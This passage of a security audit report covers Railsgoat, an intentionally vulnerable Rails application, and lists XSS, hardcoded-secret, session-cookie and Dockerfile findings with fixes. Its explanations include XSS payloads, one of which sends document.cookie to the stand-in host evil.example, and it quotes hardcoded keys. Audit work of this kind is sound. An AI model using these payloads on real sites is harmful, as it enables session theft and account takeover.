- **Explanation**: `current_user.first_name` is user-controlled profile data (set at signup/account settings). Calling `.html_safe` disables Rails' automatic HTML escaping, so any HTML/JS a user stores in their first name is rendered verbatim into the page. A payload such as `<script>fetch('https://evil.example/?c='+document.cookie)</script>` or `<img src=x onerror=...>` is executed in the browser of every visitor who views the header — including other users and administrators — enabling session/cookie theft, CSRF-token exfiltration, and full account takeover. The fix is to remove `.html_safe` (and sanitize with `sanitize`/`ERB::Util.html_escape` if markup is genuinely needed).

## app/views/sessions/new.html.erb

### [HIGH] Reflected DOM XSS via URL hash written with `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The value taken from `location.hash` is decoded and concatenated directly into an HTML string passed to `document.write`, with no escaping or sanitization. An attacker can craft a URL such as `https://host/login#x=<img src=x onerror=alert(document.cookie)>` (or `#a=<script>...</script>`) and send it to a victim. Because the payload executes in the context of the application's origin on the unauthenticated login page, the attacker can steal session cookies/CSRF tokens, phish credentials by rendering a fake login form, or redirect the user to a malicious site. The `try/catch` only suppresses errors and provides no protection. The fix is to use `textContent` (or `innerText`) on a created element instead of `document.write` with interpolated HTML.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt/secret committed to source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive/verify access tokens is a hardcoded literal in a tracked source file. Anyone with read access to the repository, a leaked artifact, or a copy of the deployed image knows the salt, so they can forge or brute-force valid access tokens offline (e.g. HMAC-based tokens become forgeable, and any password/token hashing using this salt is trivially precomputed). The value should be loaded from an environment variable / secret manager and rotated, since it must be treated as compromised.

### [MEDIUM] Hardcoded initialization vector reused across encryptions
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```ruby
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed IV embedded in the codebase means every encryption performed with this constant uses the same IV. For CBC/CTR/FBC modes this leaks equality of plaintext prefixes and enables known-plaintext/chosen-plaintext recovery of other ciphertexts, and it defeats the semantic security of the cipher. The IV must be randomly generated per encryption and stored alongside the ciphertext.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key committed to source control
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The secret key used by the application (e.g. for `MessageEncryptor`, `ActiveSupport::MessageVerifier`, signed cookies, or API token signing) is hardcoded as a literal in the repository. Anyone with read access to the source (including forks, CI logs, or a leaked `.git` directory) obtains the key and can forge signed/encrypted values, tamper with session or cookie data, and bypass integrity protections. The value is also a trivially guessable, low-entropy string, so it offers no real secrecy even if the constant were removed from view. The `if Rails.env.production?` branch is empty, meaning production deployments either fail to boot or fall back to this same weak key, so the exposure is not limited to development. The key should be sourced from an environment variable or Rails encrypted credentials (`credentials.yml.enc` / `Rails.application.credentials`) and rotated if it has ever been used in a deployed environment.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie missing HttpOnly flag enables session hijacking via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, so it is accessible to JavaScript via `document.cookie`. Any XSS flaw elsewhere in the application (Railsgoat is deliberately vulnerable) allows an attacker to read `document.cookie`, extract the `_railsgoat_session` value, and exfiltrate it to an attacker-controlled server, then replay the cookie to impersonate the victim and hijack their authenticated session. Setting `httponly: true` (the Rails default) prevents script access to the cookie and blocks this session-theft path. Additionally, no `secure: true` / `same_site` options are set, so the cookie may also be transmitted over plaintext HTTP and attached to cross-site requests.

## openshift-configs/Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The image never sets a `USER` instruction, so the entrypoint process runs as UID 0. The `chgrp -R 0` / `chmod -R g+rwX` pattern is the OpenShift arbitrary-UID convention, but it does not drop root privileges — the container's main process is still root. Any code-execution flaw in the application (or a compromised dependency) yields full root inside the container, allowing tampering with the filesystem, credential files, and lateral movement within the pod's service account token. A `USER` directive (e.g. `USER 1001`) should be added.

### [MEDIUM] End-of-life base image with unpatched runtime
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 reached end of life in March 2022 and receives no security patches; the underlying Debian stretch/buster packages are also EOL. The image therefore ships known-vulnerable Ruby stdlib, OpenSSL, and OS packages (e.g. CVEs in Ruby psych/`ERB`, OpenSSL, and Debian's `apt`/`libpq` chains). Additionally, `apt-get update` is run without `rm -rf /var/lib/apt/lists/*`, leaving package index data in the image. Pin to a supported Ruby release (3.x) and clean the apt lists.

### [LOW] `ADD .` copies the entire build context into the image
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the whole build context, which typically includes `.git/`, local `.env`/secret files, test fixtures, and any other untracked files present in the build directory. These become part of the image layer and are readable by anyone who can pull the image or exec into the pod, potentially exposing source-control history and credentials. Use `COPY` with an explicit allow-list of required paths (and a `.dockerignore`) instead.
